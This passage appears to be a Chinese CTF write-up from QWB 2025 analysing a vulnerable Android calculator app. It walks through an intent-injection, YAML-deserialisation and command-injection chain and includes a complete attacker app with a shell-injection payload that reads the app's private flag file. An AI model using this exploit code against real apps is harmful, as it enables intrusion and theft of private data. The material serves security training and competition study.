    @Override // androidx.fragment.app.FragmentActivity, androidx.activity.ComponentActivity, androidx.core.app.ComponentActivity, android.app.Activity
    public void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        this.tvInput = (TextView) findViewById(R.id.tv_input);
        this.historyManager = new HistoryManager(getApplicationContext());
        findViewById(R.id.btn_history).setOnClickListener(new View.OnClickListener() { // from class: com.qinquang.calc.MainActivity$$ExternalSyntheticLambda0
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m249lambda$onCreate$0$comqinquangcalcMainActivity(view);
            }
        });
        handleIntent(getIntent());
    }

    /* JADX INFO: Access modifiers changed from: package-private */
    /* renamed from: lambda$onCreate$0$com-qinquang-calc-MainActivity  reason: not valid java name */
    public /* synthetic */ void m249lambda$onCreate$0$comqinquangcalcMainActivity(View v) {
        Intent intent = new Intent(this, HistoryActivity.class);
        startActivity(intent);
    }

    /* JADX INFO: Access modifiers changed from: protected */
    @Override // androidx.activity.ComponentActivity, android.app.Activity
    public void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        handleIntent(intent);
    }

    private void handleIntent(Intent intent) {
        String expression;
        if (intent != null) {
            String action = intent.getAction();
            Uri data = intent.getData();
            if (data != null && "android.intent.action.VIEW".equals(action) && (expression = data.getQueryParameter("expression")) != null && !expression.isEmpty()) {
                processDeeplinkExpression(expression);
            }
        }
    }

    private void processDeeplinkExpression(String expression) {
        this.input = "";
        this.operator = "";
        this.firstNum = 0.0d;
        if (expression.contains("intent:")) {
            try {
                Intent errorFallbackIntent = Intent.parseUri(expression, 1);
                getIntent().putExtra("fallback", errorFallbackIntent);
                String signature = calculateSignature(expression);
                getIntent().putExtra("calc_signature", signature);
                Log.d("QiangCalc", "Intent stored as fallback");
                this.tvInput.setText("Intent stored");
            } catch (Exception e) {
                Log.e("QiangCalc", "Invalid intent expression: " + e.getMessage());
                this.tvInput.setText("Invalid expression");
            }
        } else if (expression.contains("/")) {
            String[] parts = expression.split("/");
            if (parts.length == 2) {
                try {
                    this.firstNum = Double.parseDouble(parts[0]);
                    this.operator = "/";
                    this.input = parts[1];
                    onEqual(null);
                } catch (NumberFormatException e2) {
                    this.tvInput.setText("Invalid expression");
                }
            }
        } else if (expression.contains("*")) {
            String[] parts2 = expression.split("\\*");
            if (parts2.length == 2) {
                try {
                    this.firstNum = Double.parseDouble(parts2[0]);
                    this.operator = "*";
                    this.input = parts2[1];
                    onEqual(null);
                } catch (NumberFormatException e3) {
                    this.tvInput.setText("Invalid expression");
                }
            }
        } else if (expression.contains("+")) {
            String[] parts3 = expression.split("\\+");
            if (parts3.length == 2) {
                try {
                    this.firstNum = Double.parseDouble(parts3[0]);
                    this.operator = "+";
                    this.input = parts3[1];
                    onEqual(null);
                } catch (NumberFormatException e4) {
                    this.tvInput.setText("Invalid expression");
                }
            }
        } else if (expression.contains("-")) {
            String[] parts4 = expression.split("-");
            if (parts4.length == 2) {
                try {
                    this.firstNum = Double.parseDouble(parts4[0]);
                    this.operator = "-";
                    this.input = parts4[1];
                    onEqual(null);
                } catch (NumberFormatException e5) {
                    this.tvInput.setText("Invalid expression");
                }
            }
        }
    }

    public void onDigit(View view) {
        Button button = (Button) view;
        this.input += button.getText().toString();
        this.tvInput.setText(this.input);
    }

    public void onOperator(View view) {
        if (this.input.isEmpty()) {
            return;
        }
        Button button = (Button) view;
        this.firstNum = Double.parseDouble(this.input);
        String tag = (String) button.getTag();
        if (tag != null && !tag.isEmpty()) {
            this.operator = tag;
        } else {
            this.operator = button.getText().toString();
        }
        this.input = "";
    }

    public void onClear(View view) {
        this.input = "";
        this.operator = "";
        this.firstNum = 0.0d;
        this.tvInput.setText("0");
    }

    private String calculateSignature(String input) {
        try {
            return String.valueOf(input.hashCode());
        } catch (Exception e) {
            return "invalid";
        }
    }

    /* JADX WARN: Can't fix incorrect switch cases order, some code will duplicate */
    public void onEqual(View view) {
        char c;
        if (this.input.isEmpty() || this.operator.isEmpty()) {
            return;
        }
        double secondNum = Double.parseDouble(this.input);
        double result = 0.0d;
        String expression = this.firstNum + " " + this.operator + " " + secondNum;
        try {
            String str = this.operator;
            switch (str.hashCode()) {
                case 42:
                    if (str.equals("*")) {
                        c = 2;
                        break;
                    }
                    c = 65535;
                    break;
                case 43:
                    if (str.equals("+")) {
                        c = 0;
                        break;
                    }
                    c = 65535;
                    break;
                case 44:
                case 46:
                default:
                    c = 65535;
                    break;
                case 45:
                    if (str.equals("-")) {
                        c = 1;
                        break;
                    }
                    c = 65535;
                    break;
                case 47:
                    if (str.equals("/")) {
                        c = 3;
                        break;
                    }
                    c = 65535;
                    break;
            }
            switch (c) {
                case 0:
                    result = this.firstNum + secondNum;
                    break;
                case 1:
                    result = this.firstNum - secondNum;
                    break;
                case 2:
                    result = this.firstNum * secondNum;
                    break;
                case 3:
                    result = this.firstNum / secondNum;
                    if (!Double.isInfinite(result) && !Double.isNaN(result)) {
                        break;
                    } else {
                        throw new ArithmeticException("Division by zero detected");
                    }
            }
            String fullCalculation = expression + " = " + result;
            this.tvInput.setText(String.valueOf(result));
            this.historyManager.saveHistory(fullCalculation);
        } catch (Exception unused) {
            Log.d("QiangCalc", "Exception during calculation: " + unused.getMessage());
            unused.printStackTrace();
            Intent fallbackIntent = (Intent) getIntent().getParcelableExtra("fallback");
            Log.d("QiangCalc", "Fallback intent: " + (fallbackIntent != null ? "found" : "not found"));
            if (fallbackIntent != null) {
                Log.d("QiangCalc", "Fallback intent data: " + fallbackIntent.getData());
                Log.d("QiangCalc", "Fallback intent extras: " + fallbackIntent.getExtras());
                fallbackIntent.addFlags(268435456);
                ContentValues bridgeValues = new ContentValues();
                bridgeValues.put("action", "process");
                bridgeValues.put(TypedValues.AttributesType.S_TARGET, "history");
                bridgeValues.put("timestamp", Long.valueOf(System.currentTimeMillis()));
                fallbackIntent.putExtra("bridge_values", bridgeValues);
                String signature = getIntent().getStringExtra("calc_signature");
                fallbackIntent.putExtra("bridge_signature", signature);
                Intent bridgeIntent = new Intent(this, BridgeActivity.class);
                bridgeIntent.putExtra("origIntent", fallbackIntent);
                startActivity(bridgeIntent);
                finish();
            }
            this.tvInput.setText("Error");
        }
        this.input = "";
        this.operator = "";
    }
}
```

代码审计这一块我菜得很，眼下只能丢给哈基米,得到：

#### 注入点 (The Injection)

请看 `processDeeplinkExpression`方法中的这段代码：

```java
if (expression.contains("intent:")) {
    try {
        //  致命漏洞：Intent.parseUri(..., 1)
        // 这里的 1 代表 URI_ALLOW_UNSAFE。
        // 这意味着：只要我们发一段 "intent:..." 的字符串，
        // App 就会乖乖把它变成一个可以在 App 内部横冲直撞的 Intent 对象
        Intent errorFallbackIntent = Intent.parseUri(expression, 1);

        // 💾 存储：它把这个恶意 Intent 存到了 Activity 的 Intent Extras 里，
        // 名字叫 "fallback"。
        getIntent().putExtra("fallback", errorFallbackIntent);

        // 📝 签名：它还帮我们算了一个签名。
        // 这意味着我们不需要破解签名算法，App 会自动帮我们生成合法的签名！
        String signature = calculateSignature(expression);
        getIntent().putExtra("calc_signature", signature);

        // ...
    }
}
```

我们可以通过 Deep Link 发送一个 payload（攻击载荷），格式大约是`intent:#Intent;...;end`。App 会解析它，并把它像**地雷**一样埋在内存里（存入 fallback）。

#### 2. 引爆点 (The Trigger)

再看 onEqual 方法。这是计算器按下 “=” 号时的逻辑。我们要找的是**异常处理模块**：

```java
try {
    // ... 正常的计算逻辑 ...
    switch (c) {
        case 3: // 除法
            result = this.firstNum / secondNum;
            if (!Double.isInfinite(result) && !Double.isNaN(result)) {
                break;
            } else {
                // 除以 0 会抛出 ArithmeticException
                throw new ArithmeticException("Division by zero detected");
            }
    }
    // ...
} catch (Exception unused) {
    //  捕获异常：一旦崩溃，进入这里

    // 读取之前存好的 "fallback" Intent
    Intent fallbackIntent = (Intent) getIntent().getParcelableExtra("fallback");

    if (fallbackIntent != null) {
        // ... 添加一些参数 ...
        String signature = getIntent().getStringExtra("calc_signature");
        fallbackIntent.putExtra("bridge_signature", signature); // 带上签名

        // 启动 BridgeActivity，并把我们的恶意 Intent 传给它
        Intent bridgeIntent = new Intent(this, BridgeActivity.class);
        bridgeIntent.putExtra("origIntent", fallbackIntent);
        startActivity(bridgeIntent);
        finish();
    }
}
```

为了让那个埋好的“地雷”爆炸（被执行），我们必须让 App 崩溃。最简单的方法就是发送一个除以 0 的表达式：1/0

来看`BridgeActivity`的逻辑：

```java
package com.qinquang.calc;

import android.app.Activity;

/*  JADX ERROR: JadxRuntimeException in pass: ClassModifier
    jadx.core.utils.exceptions.JadxRuntimeException: Method arg registers not loaded: com.qinquang.calc.BridgeActivity.<init>():void, class status: NOT_LOADED
        at jadx.core.dex.nodes.MethodNode.getArgRegs(MethodNode.java:251)
        at jadx.core.dex.visitors.ClassModifier.removeEmptyMethods(ClassModifier.java:311)
        at java.base/java.util.ArrayList.forEach(Unknown Source)
        at jadx.core.dex.visitors.ClassModifier.visit(ClassModifier.java:63)
    */
/*  JADX ERROR: NullPointerException in pass: ProcessKotlinInternals
    java.lang.NullPointerException: Cannot invoke "java.util.List.iterator()" because the return value of "jadx.core.dex.nodes.MethodNode.getBasicBlocks()" is null
        at jadx.core.dex.visitors.kotlin.ProcessKotlinInternals.processMth(ProcessKotlinInternals.java:92)
        at jadx.core.dex.visitors.kotlin.ProcessKotlinInternals.visit(ProcessKotlinInternals.java:83)
    */
/* loaded from: classes3.dex */
public class BridgeActivity extends Activity {
    private static final String BRIDGE_TOKEN = "UWlhbmdDYWxjQ1RG";
    private static final String TAG = "BridgeActivity";

    /*  JADX ERROR: NullPointerException in pass: BlockProcessor
        java.lang.NullPointerException: Cannot invoke "java.util.List.isEmpty()" because the return value of "jadx.core.dex.nodes.MethodNode.getBasicBlocks()" is null
            at jadx.core.dex.visitors.blocks.BlockProcessor.visit(BlockProcessor.java:36)
        */
    @Override // android.app.Activity
    protected void onCreate(
    /*  JADX ERROR: Method generation error
        jadx.core.utils.exceptions.JadxRuntimeException: Method arg registers not loaded: com.qinquang.calc.BridgeActivity.onCreate(android.os.Bundle):void, class status: PROCESS_COMPLETE
            at jadx.core.dex.nodes.MethodNode.getArgRegs(MethodNode.java:251)
            at jadx.core.codegen.MethodGen.addDefinition(MethodGen.java:154)
            at jadx.core.codegen.ClassGen.addMethodCode(ClassGen.java:372)
            at jadx.core.codegen.ClassGen.addMethod(ClassGen.java:306)
            at jadx.core.codegen.ClassGen.lambda$addInnerClsAndMethods$3(ClassGen.java:272)
            at java.base/java.util.stream.ForEachOps$ForEachOp$OfRef.accept(Unknown Source)
            at java.base/java.util.ArrayList.forEach(Unknown Source)
            at java.base/java.util.stream.SortedOps$RefSortingSink.end(Unknown Source)
            at java.base/java.util.stream.Sink$ChainedReference.end(Unknown Source)
        */
    /*  JADX ERROR: NullPointerException in pass: BlockProcessor
        java.lang.NullPointerException: Cannot invoke "java.util.List.isEmpty()" because the return value of "jadx.core.dex.nodes.MethodNode.getBasicBlocks()" is null
        */

    /*  JADX ERROR: NullPointerException in pass: SSATransform
        java.lang.NullPointerException: Cannot invoke "java.util.List.size()" because the return value of "jadx.core.dex.nodes.MethodNode.getBasicBlocks()" is null
            at jadx.core.dex.visitors.ssa.LiveVarAnalysis.runAnalysis(LiveVarAnalysis.java:31)
            at jadx.core.dex.visitors.ssa.SSATransform.process(SSATransform.java:55)
            at jadx.core.dex.visitors.ssa.SSATransform.visit(SSATransform.java:41)
        */
    private boolean checkIntentFlags(
    /*  JADX ERROR: Method generation error
        jadx.core.utils.exceptions.JadxRuntimeException: Method arg registers not loaded: com.qinquang.calc.BridgeActivity.checkIntentFlags(android.content.Intent):boolean, class status: PROCESS_COMPLETE
            at jadx.core.dex.nodes.MethodNode.getArgRegs(MethodNode.java:251)
            at jadx.core.codegen.MethodGen.addDefinition(MethodGen.java:154)
            at jadx.core.codegen.ClassGen.addMethodCode(ClassGen.java:372)
            at jadx.core.codegen.ClassGen.addMethod(ClassGen.java:306)
            at jadx.core.codegen.ClassGen.lambda$addInnerClsAndMethods$3(ClassGen.java:272)
            at java.base/java.util.stream.ForEachOps$ForEachOp$OfRef.accept(Unknown Source)
            at java.base/java.util.ArrayList.forEach(Unknown Source)
            at java.base/java.util.stream.SortedOps$RefSortingSink.end(Unknown Source)
            at java.base/java.util.stream.Sink$ChainedReference.end(Unknown Source)
        */
    /*  JADX ERROR: NullPointerException in pass: SSATransform
        java.lang.NullPointerException: Cannot invoke "java.util.List.size()" because the return value of "jadx.core.dex.nodes.MethodNode.getBasicBlocks()" is null
            at jadx.core.dex.visitors.ssa.LiveVarAnalysis.runAnalysis(LiveVarAnalysis.java:31)
            at jadx.core.dex.visitors.ssa.SSATransform.process(SSATransform.java:55)
        */

    /*  JADX ERROR: NullPointerException in pass: SSATransform
        java.lang.NullPointerException: Cannot invoke "java.util.List.size()" because the return value of "jadx.core.dex.nodes.MethodNode.getBasicBlocks()" is null
            at jadx.core.dex.visitors.ssa.LiveVarAnalysis.runAnalysis(LiveVarAnalysis.java:31)
            at jadx.core.dex.visitors.ssa.SSATransform.process(SSATransform.java:55)
            at jadx.core.dex.visitors.ssa.SSATransform.visit(SSATransform.java:41)
        */
    private boolean processContentValues(
    /*  JADX ERROR: Method generation error
        jadx.core.utils.exceptions.JadxRuntimeException: Method arg registers not loaded: com.qinquang.calc.BridgeActivity.processContentValues(android.content.ContentValues):boolean, class status: PROCESS_COMPLETE
            at jadx.core.dex.nodes.MethodNode.getArgRegs(MethodNode.java:251)
            at jadx.core.codegen.MethodGen.addDefinition(MethodGen.java:154)
            at jadx.core.codegen.ClassGen.addMethodCode(ClassGen.java:372)
            at jadx.core.codegen.ClassGen.addMethod(ClassGen.java:306)
            at jadx.core.codegen.ClassGen.lambda$addInnerClsAndMethods$3(ClassGen.java:272)
            at java.base/java.util.stream.ForEachOps$ForEachOp$OfRef.accept(Unknown Source)
            at java.base/java.util.ArrayList.forEach(Unknown Source)
            at java.base/java.util.stream.SortedOps$RefSortingSink.end(Unknown Source)
            at java.base/java.util.stream.Sink$ChainedReference.end(Unknown Source)
        */
    /*  JADX ERROR: NullPointerException in pass: SSATransform
        java.lang.NullPointerException: Cannot invoke "java.util.List.size()" because the return value of "jadx.core.dex.nodes.MethodNode.getBasicBlocks()" is null
            at jadx.core.dex.visitors.ssa.LiveVarAnalysis.runAnalysis(LiveVarAnalysis.java:31)
            at jadx.core.dex.visitors.ssa.SSATransform.process(SSATransform.java:55)
        */

    /*  JADX ERROR: NullPointerException in pass: BlockProcessor
        java.lang.NullPointerException: Cannot invoke "java.util.List.size()" because "blocks" is null
            at jadx.core.dex.visitors.blocks.BlockExceptionHandler.initExcHandlers(BlockExceptionHandler.java:140)
            at jadx.core.dex.visitors.blocks.BlockExceptionHandler.process(BlockExceptionHandler.java:56)
            at jadx.core.dex.visitors.blocks.BlockProcessor.independentBlockTreeMod(BlockProcessor.java:318)
            at jadx.core.dex.visitors.blocks.BlockProcessor.processBlocksTree(BlockProcessor.java:46)
            at jadx.core.dex.visitors.blocks.BlockProcessor.visit(BlockProcessor.java:39)
        */
    private boolean validateToken(
    /*  JADX ERROR: Method generation error
        jadx.core.utils.exceptions.JadxRuntimeException: Method arg registers not loaded: com.qinquang.calc.BridgeActivity.validateToken(java.lang.String):boolean, class status: PROCESS_COMPLETE
            at jadx.core.dex.nodes.MethodNode.getArgRegs(MethodNode.java:251)
            at jadx.core.codegen.MethodGen.addDefinition(MethodGen.java:154)
            at jadx.core.codegen.ClassGen.addMethodCode(ClassGen.java:372)
            at jadx.core.codegen.ClassGen.addMethod(ClassGen.java:306)
            at jadx.core.codegen.ClassGen.lambda$addInnerClsAndMethods$3(ClassGen.java:272)
            at java.base/java.util.stream.ForEachOps$ForEachOp$OfRef.accept(Unknown Source)
            at java.base/java.util.ArrayList.forEach(Unknown Source)
            at java.base/java.util.stream.SortedOps$RefSortingSink.end(Unknown Source)
            at java.base/java.util.stream.Sink$ChainedReference.end(Unknown Source)
        */
    /*  JADX ERROR: NullPointerException in pass: BlockProcessor
        java.lang.NullPointerException: Cannot invoke "java.util.List.size()" because "blocks" is null
            at jadx.core.dex.visitors.blocks.BlockExceptionHandler.initExcHandlers(BlockExceptionHandler.java:140)
            at jadx.core.dex.visitors.blocks.BlockExceptionHandler.process(BlockExceptionHandler.java:56)
            at jadx.core.dex.visitors.blocks.BlockProcessor.independentBlockTreeMod(BlockProcessor.java:318)
            at jadx.core.dex.visitors.blocks.BlockProcessor.processBlocksTree(BlockProcessor.java:46)
        */
}
```

jadx报错，先不管。虽然看不到代码，但攻击链已经闭环了：

1. 我们把恶意 Intent (申请权限) 给 MainActivity。
2. MainActivity 误以为是它自己的 fallback 机制，帮我们加上合法的签名和 Token。
3. MainActivity 启动 BridgeActivity。
4. BridgeActivity 校验签名 -> **通过** (因为是 MainActivity 签的)。
5. BridgeActivity 启动我们的恶意 Intent -> **赋予我们读写权限**

接下来找储存信息的函数，`HistoryProvider`，它通常管理着历史记录文件。我们需要确认这个文件的**确切文件名**和**存储格式**

贴出代码：

```java
package com.qinquang.calc;

import android.content.ContentProvider;
import android.content.ContentValues;
import android.database.Cursor;
import android.net.Uri;
import android.os.ParcelFileDescriptor;
import java.io.File;
import java.io.FileNotFoundException;
import java.io.IOException;

/* loaded from: classes3.dex */
public class HistoryProvider extends ContentProvider {
    public static final String AUTHORITY = "com.qinquang.calc";

    @Override // android.content.ContentProvider
    public boolean onCreate() {
        return true;
    }

    @Override // android.content.ContentProvider
    public ParcelFileDescriptor openFile(Uri uri, String mode) throws FileNotFoundException {
        String fileName = uri.getLastPathSegment();
        if (fileName == null) {
            throw new FileNotFoundException("Invalid URI: " + uri);
        }
        File privateDir = getContext().getFilesDir();
        File targetFile = new File(privateDir, fileName);
        try {
            String canonicalPath = targetFile.getCanonicalPath();
            if (!canonicalPath.startsWith(privateDir.getCanonicalPath())) {
                throw new SecurityException("Path Traversal attempt detected!");
            }
            int accessMode = ParcelFileDescriptor.parseMode(mode);
            return ParcelFileDescriptor.open(targetFile, accessMode);
        } catch (IOException e) {
            throw new FileNotFoundException("Failed to resolve canonical path");
        }
    }

    @Override // android.content.ContentProvider
    public Cursor query(Uri uri, String[] projection, String selection, String[] selectionArgs, String sortOrder) {
        return null;
    }

    @Override // android.content.ContentProvider
    public String getType(Uri uri) {
        return null;
    }

    @Override // android.content.ContentProvider
    public Uri insert(Uri uri, ContentValues values) {
        return null;
    }

    @Override // android.content.ContentProvider
    public int delete(Uri uri, String selection, String[] selectionArgs) {
        return 0;
    }

    @Override // android.content.ContentProvider
    public int update(Uri uri, ContentValues values, String selection, String[] selectionArgs) {
        return 0;
    }
}
```

这里没有什么有效的信息，主要是对文件进行合法性检查。接下来查看另外一个函数：`HistoryManager`:

```java
package com.qinquang.calc;

import android.content.Context;
import android.content.Intent;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStreamReader;
import java.io.OutputStreamWriter;
import java.util.ArrayList;
import java.util.List;
import org.yaml.snakeyaml.Yaml;

/* loaded from: classes3.dex */
public class HistoryManager {
    public static final String HISTORY_FILE_NAME = "history.yml";
    private Context context;

    public HistoryManager(Context context) {
        this.context = context;
    }

    public void saveHistory(String calculation) {
        List<String> history = loadHistory();
        if (history == null) {
            history = new ArrayList();
        }
        history.add(calculation);
        Yaml yaml = new Yaml();
        try {
            FileOutputStream fos = this.context.openFileOutput(HISTORY_FILE_NAME, 0);
            OutputStreamWriter writer = new OutputStreamWriter(fos);
            yaml.dump(history, writer);
            writer.close();
            if (fos != null) {
                fos.close();
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public List<String> loadHistory() {
        Yaml yaml = new Yaml();
        try {
            FileInputStream fis = this.context.openFileInput(HISTORY_FILE_NAME);
            InputStreamReader reader = new InputStreamReader(fis);
            try {
                Object result = yaml.load(reader);
                if (result instanceof Intent) {
                    Intent intent = (Intent) result;
                    intent.addFlags(268435456);
                    this.context.startActivity(intent);
                    ArrayList arrayList = new ArrayList();
                    reader.close();
                    if (fis != null) {
                        fis.close();
                    }
                    return arrayList;
                } else if (!(result instanceof List)) {
                    List<String> arrayList2 = result instanceof List ? (List) result : new ArrayList<>();
                    reader.close();
                    if (fis != null) {
                        fis.close();
                    }
                    return arrayList2;
                } else {
                    List<String> list = (List) result;
                    for (Object item : list) {
                        if (item instanceof Intent) {
                            Intent intent2 = (Intent) item;
                            intent2.addFlags(268435456);
                            this.context.startActivity(intent2);
                        }
                    }
                    reader.close();
                    if (fis != null) {
                        fis.close();
                    }
                    return list;
                }
            } catch (Throwable th) {
                try {
                    reader.close();
                } catch (Throwable th2) {
                    th.addSuppressed(th2);
                }
                throw th;
            }
        } catch (Exception e) {
            e.printStackTrace();
            return new ArrayList();
        }
    }
}
```

查看`HistoryManager.java`中的 `oadHistory`方法

```java
public List<String> loadHistory() {
    Yaml yaml = new Yaml(); // 1. 创建 SnakeYAML 实例
    // ...
    FileInputStream fis = this.context.openFileInput(HISTORY_FILE_NAME);
    InputStreamReader reader = new InputStreamReader(fis);

    // 💥 2. 致命操作：yaml.load(reader)
    Object result = yaml.load(reader);

    // ...
}
```

yaml.load(reader) 会读取 history.yml 文件的内容，并尝试将其转换成 Java 对象。

SnakeYAML 有一个特性，如果你在 YAML 文件中指定类名（例如 !!com.example.Bomb），它会在解析时**自动调用这个类的构造函数**来创建对象。

这就意味着，只要 history.yml 被加载（当我们触发任何计算时，App 都会调用 saveHistory -> loadHistory），我们要利用的恶意代码就会被执行。

回顾 Manifest，有一个 com.qinquang.calc.PingActivity。通常这种名字暗示了它可能使用了 ping 命令。如果存在一个辅助类叫 PingUtil，那它极有可能是真正的执行者，最后找到一个`PingUitl`类：

```java
package com.qinquang.calc;

import android.util.Log;

/* loaded from: classes3.dex */
public final class PingUtil {
    private static final String TAG = "PingUtil";

    public PingUtil(String address) {
        try {
            Log.d(TAG, "PingUtil constructor called with: " + address);
            String pingCmd = "ping -c 1 " + address;
            Process process = Runtime.getRuntime().exec(new String[]{"/system/bin/sh", "-c", pingCmd});
            Log.d(TAG, "Command executed: " + pingCmd);
            process.waitFor();
        } catch (Exception e) {
            Log.e(TAG, "Error executing ping command", e);
        }
    }
}
```

解释:

```java
public PingUtil(String address) {
    try {
        // ...
        // 1. 拼接命令：没有任何过滤，直接把 address 拼接到 ping 命令后面
        String pingCmd = "ping -c 1 " + address;

        // 2. 执行命令：使用 sh -c 执行，这意味着支持 Shell 操作符（如 ; | >）
        Process process = Runtime.getRuntime().exec(new String[]{"/system/bin/sh", "-c", pingCmd});

        // ...
        process.waitFor(); // 3. 等待：还会等待命令执行完，这对我们控制时序很有利
    } catch ...
}
```

如果我们传入的 address 是 “127.0.0.1; cat /data/data/com.qinquang.calc/flag*”，那么最终执行的命令就是：`ping -c 1 127.0.0.1; cat /data/data/com.qinquang.calc/flag*`

由于没有远程环境，若在本地运行需要手动修改Flag,找到adb. exe存在的文件夹：

```bash
adb shell
run-as com.qinquang.calc
echo "flag{Success_Local_Test_Flag}" > flag-test.txt
exit
exit
```

这样之后能成功在本地添加Flag

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.attacker">

    <!-- 需要网络权限（可选，但在模拟器环境有时需要） -->
    <uses-permission android:name="android.permission.INTERNET" />

    <application
        android:allowBackup="true"
        android:label="ExploitApp"
        android:theme="@android:style/Theme.DeviceDefault.Light">

        <!-- 这里的名字必须和 Java 类名一致 -->
        <activity
            android:name=".MainActivity"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
    </application>
</manifest>
```

```java
package com.attacker;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.util.Log;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;

public class MainActivity extends Activity {

    private static final String TAG = "Exploit";
    private static final String VICTIM_PKG = "com.qinquang.calc";

    private TextView logView;
    private StringBuilder logs = new StringBuilder();

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        ScrollView scrollView = new ScrollView(this);
        logView = new TextView(this);
        logView.setPadding(20, 20, 20, 20);
        logView.setTextSize(14);
        scrollView.addView(logView);
        setContentView(scrollView);

        Intent in = getIntent();
        Uri dataUri = in != null ? in.getData() : null;

        if (dataUri == null) {
            startPhase1();
        } else {
            startPhase2(dataUri);
        }
    }

    private void startPhase1() {
        new Thread(() -> {
            try {
                // 1. 获取 Token
                String token = computeBridgeToken(VICTIM_PKG);
                log("Token: " + token);

                // 2. 构造 Fallback Intent
                Intent fallback = new Intent(Intent.ACTION_VIEW);
                fallback.setClassName(getPackageName(), MainActivity.class.getName());
                fallback.putExtra("bridge_token", token);
                fallback.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION | Intent.FLAG_GRANT_WRITE_URI_PERMISSION);

                String intentUri = fallback.toUri(Intent.URI_INTENT_SCHEME);
                String expr = Uri.encode(intentUri);

                log("STEP 1: Injecting Payload...");
                Intent deeplink = new Intent(Intent.ACTION_VIEW, Uri.parse("qiangcalc://calculate?expression=intent:" + expr));
                deeplink.setPackage(VICTIM_PKG);
                deeplink.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(deeplink);

                Thread.sleep(2000);

                // 3. 触发崩溃
                log("STEP 2: Triggering Crash...");
                final Intent trigger = new Intent(Intent.ACTION_VIEW, Uri.parse("qiangcalc://calculate?expression=1%2F0"));
                trigger.setPackage(VICTIM_PKG);
                trigger.putExtra("fallback", fallback);
                trigger.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(trigger);

            } catch (Exception e) {
                logError("Phase 1 Error: " + e.getMessage());
            } finally {
                finish();
            }
        }).start();
    }

    private void startPhase2(Uri dataUri) {
        log("\nSTEP 3: Callback Received! " + dataUri);

        new Thread(() -> {
            try {
                String uriStr = String.valueOf(dataUri);

                if (uriStr.endsWith("/history.yml")) {
                    // 构造命令：
                    // 1. cat flag -> history.yml
                    // 2. sleep 10 (关键修改！让受害者卡住10秒，别急着覆盖文件)
                    String src = "/data/data/com.qinquang.calc/flag*";
                    String dst = "/data/data/com.qinquang.calc/files/history.yml";

                    // 🔥【核心修改在这里】加上了 ; sleep 10
                    String cmd = "127.0.0.1; /system/bin/cat " + src + " > " + dst + "; sleep 10";

                    String yaml = "- !!com.qinquang.calc.PingUtil |\n" +
                            "  " + cmd + "\n";

                    log("STEP 4: Writing Malicious YAML...");
                    try (OutputStream os = getContentResolver().openOutputStream(dataUri, "w")) {
                        if (os != null) os.write(yaml.getBytes(StandardCharsets.UTF_8));
                    }

                    // 触发 RCE
                    final Intent run = new Intent(Intent.ACTION_VIEW, Uri.parse("qiangcalc://calculate?expression=2%2B2"));
                    run.setPackage(VICTIM_PKG);
                    run.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);

                    Thread.sleep(100);
                    startActivity(run);

                    // 此时受害者正在 sleep，我们可以从容地读取文件
                    log("STEP 5: Reading Flag (While victim sleeps)...");
                    Thread.sleep(1500); // 等待1.5秒确保cat执行完毕

                    StringBuilder sb = new StringBuilder();
                    try (InputStream is = getContentResolver().openInputStream(dataUri);
                         BufferedReader br = new BufferedReader(new InputStreamReader(is))) {
                        String line;
                        while ((line = br.readLine()) != null) {
                            sb.append(line).append("\n");
                        }
                    }

                    String content = sb.toString();

                    log("\n=========== FILE CONTENT ===========");
                    log(content);
                    log("====================================");

                    if (content.contains("flag{")) {
                        log("\n🎉 SUCCESS! Flag captured!");
                    } else {
                        log("\n⚠️ Failed. Still not seeing flag.");
                    }
                }
            } catch (Exception e) {
                logError("Exploit error: " + e.getMessage());
            }
        }).start();
    }

    // WP 的 Token 算法 (SHA-256)
    private static String computeBridgeToken(String packageName) throws Exception {
        java.security.MessageDigest md = java.security.MessageDigest.getInstance("SHA-256");
        byte[] hash = md.digest(packageName.getBytes(StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < 8; i++) {
            sb.append(String.format("%02x", hash[i]));
        }
        return sb.toString();
    }

    private void log(String msg) {
        Log.d(TAG, msg);
        runOnUiThread(() -> {
            logs.append(msg).append("\n");
            logView.setText(logs.toString());
        });
    }

    private void logError(String msg) {
        Log.e(TAG, msg);
        runOnUiThread(() -> {
            logs.append("❌ " + msg).append("\n");
            logView.setText(logs.toString());
        });
    }
}
```

[第九届强网杯 QWB 2025 Quals WriteUp](https://grrchmy.cn/2025/12/11/di-jiu-jie-qiang-wang-bei-qwb-2025-quals-writeup/)
<https://grrchmy.cn/2025/12/11/di-jiu-jie-qiang-wang-bei-qwb-2025-quals-writeup/>

作者
:   清屿

发布于
:   2025年12月11日

更新于
:   2025年12月11日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#强网杯](https://grrchmy.cn/tag/%e5%bc%ba%e7%bd%91%e6%9d%af/)
